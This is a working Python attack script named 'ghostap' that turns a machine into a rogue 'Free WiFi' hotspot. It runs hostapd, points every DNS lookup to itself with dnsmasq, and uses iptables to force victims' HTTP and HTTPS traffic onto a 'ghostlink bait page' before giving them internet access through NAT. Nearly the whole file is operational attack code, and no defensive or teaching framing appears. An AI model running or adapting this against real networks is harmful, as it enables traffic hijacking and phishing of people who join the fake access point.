#!/usr/bin/env python3
"""
ghostap — turn the box into a fake "Free WiFi" hotspot.

Anyone who joins gets:
  * DHCP from us (they become a captive portal automatically)
  * DNS hijacked: every domain resolves to us
  * all port-80 traffic redirected to the ghostlink bait page
  * 443 forwarded too (self-signed cert warning, but the page still loads)
  * real internet via NAT once they "verify"

Usage:
  sudo python3 ghostap.py                 # start (needs root)
  sudo python3 ghostap.py --stop          # tear down
"""
import os, sys, subprocess, time, signal, argparse

BASE   = os.path.dirname(os.path.abspath(__file__))
IFACE  = "wlan0"            # AP interface
UPSTREAM = "eth0"           # interface with internet
AP_IP  = "10.13.37.1"
PORTAL = "8080"             # ghostlink listens here
RUN    = "/tmp/ghostap"
HOSTAPD_CONF = os.path.join(RUN, "hostapd.conf")
DNSMASQ_CONF = os.path.join(RUN, "dnsmasq.conf")

procs = []


def sh(cmd, check=True):
    print(f"  $ {cmd}")
    return subprocess.run(cmd, shell=True, check=check)


def write_confs():
    os.makedirs(RUN, exist_ok=True)
    with open(HOSTAPD_CONF, "w") as f:
        f.write(f"""interface={IFACE}
driver=nl80211
ssid=Free WiFi
hw_mode=g
channel=6
wmm_enabled=1
auth_algs=1
wpa=2
wpa_passphrase=freewifi123
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
""")
    with open(DNSMASQ_CONF, "w") as f:
        f.write(f"""interface={IFACE}
bind-interfaces
dhcp-range=10.13.37.10,10.13.37.200,12h
dhcp-option=3,{AP_IP}
dhcp-option=6,{AP_IP}
address=/#/{AP_IP}
""")
    # hostapd needs the interface to be up + unmanaged by NetworkManager
    sh(f"nmcli device set {IFACE} managed no", check=False)
    sh(f"rfkill unblock wifi", check=False)
    sh(f"ip link set {IFACE} down", check=False)
    sh(f"ip addr flush dev {IFACE}", check=False)
    sh(f"ip addr add {AP_IP}/24 dev {IFACE}")
    sh(f"ip link set {IFACE} up")


def nat():
    sh(f"sysctl -w net.ipv4.ip_forward=1")
    # redirect portal traffic, then NAT everything else out to the internet
    sh(f"iptables -t nat -F PREROUTING", check=False)
    sh(f"iptables -t nat -A PREROUTING -i {IFACE} -p tcp --dport 80 "
       f"-j DNAT --to-destination {AP_IP}:{PORTAL}")
    sh(f"iptables -t nat -A PREROUTING -i {IFACE} -p tcp --dport 443 "
       f"-j DNAT --to-destination {AP_IP}:{PORTAL}")
    sh(f"iptables -t nat -A POSTROUTING -o {UPSTREAM} -j MASQUERADE")
    sh(f"iptables -A FORWARD -i {IFACE} -o {UPSTREAM} -j ACCEPT")
    sh(f"iptables -A FORWARD -i {UPSTREAM} -o {IFACE} -m state --state RELATED,ESTABLISHED -j ACCEPT")


def start():
    if os.geteuid() != 0:
        sys.exit("run with sudo")
    print("[*] writing configs")
    write_confs()
    print("[*] starting hostapd")
    procs.append(subprocess.Popen(["hostapd", HOSTAPD_CONF]))
    time.sleep(2)
    print("[*] starting dnsmasq")
    procs.append(subprocess.Popen(["dnsmasq", "-C", DNSMASQ_CONF, "--no-daemon", "-d"]))
    print("[*] applying NAT")
    nat()
    print("[*] starting portal")
    env = dict(os.environ, PORTAL_PORT=PORTAL)
    procs.append(subprocess.Popen([sys.executable, os.path.join(BASE, "server.py"),
                                   "--port", PORTAL, "--no-tls"], env=env))
    print(f"""
[+] hotspot up — SSID "Free WiFi" / pass freewifi123
[+] portal: http://{AP_IP}:{PORTAL}/   console: /console
[+] Ctrl-C to stop
""")
    try:
        while True:
            time.sleep(1)
            for p in procs:
                if p.poll() is not None:
                    print(f"[!] {p.args[0]} died ({p.returncode})")
                    stop()
                    return
    except KeyboardInterrupt:
        stop()


def stop():
    print("[*] tearing down")
    for p in procs:
        try: p.terminate()
        except Exception: pass
    sh(f"iptables -t nat -F PREROUTING", check=False)
    sh(f"iptables -t nat -D POSTROUTING -o {UPSTREAM} -j MASQUERADE", check=False)
    sh(f"ip addr flush dev {IFACE}", check=False)
    sh(f"nmcli device set {IFACE} managed yes", check=False)
    print("[+] down")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--stop", action="store_true")
    ap.add_argument("--iface", default=IFACE)
    ap.add_argument("--upstream", default=UPSTREAM)
    a = ap.parse_args()
    IFACE, UPSTREAM = a.iface, a.upstream
    stop() if a.stop else start()
